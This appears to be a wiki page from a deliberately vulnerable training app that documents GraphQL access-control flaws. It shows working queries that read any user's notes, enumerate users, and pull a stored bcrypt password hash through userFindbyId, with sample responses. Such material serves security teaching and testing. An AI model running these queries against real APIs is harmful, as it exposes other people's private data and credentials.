### Introduction

Access Control issues can exist in Graphql

### Technical Details


1) The `readNote` query can be used to read any notes from the endpoint

```
query {
	readNote(name:"test"){
		id,
    name,
    body,
    created_date,
    user,
    type,
    no
  
  
}
}
```

2) The `updateUserUploadFile` mutation can be called by any authenticated user - https://github.com/TiiZss/dvws-node/wiki/GraphQL-

3) The `userSearchByUsername` query can be used to access information about any user

```

Request:

query {
  userSearchByUsername(username: "test")
  {
    id,
username,
    password,
    admin
    
  }
}

Respose:
{
  "data": {
    "userSearchByUsername": [
      {
        "id": "61ba33fda2b09f19c069363e",
        "username": "test",
        "password": null,
        "admin": false
      }
    ]
  }
}
```
This query by default does not provide the password hash. However `userFindbyId` can be used to get this password hash.

```
Request:

  query {
  userFindbyId(id: "61ba33fda2b09f19c069363e")
  {
	username,
	password,
	admin
  }
}


Response:

{
  "data": {
    "userFindbyId": {
      "username": "test",
      "password": "$2b$10$ZdP85I0w91KePs9FoGVr1O9wq1SthzQNSYXGjufAPw6aGN/qvaHuS",
      "admin": false
    }
  }
}



```

### References

* https://www.youtube.com/watch?v=NPDp7GHmMa0
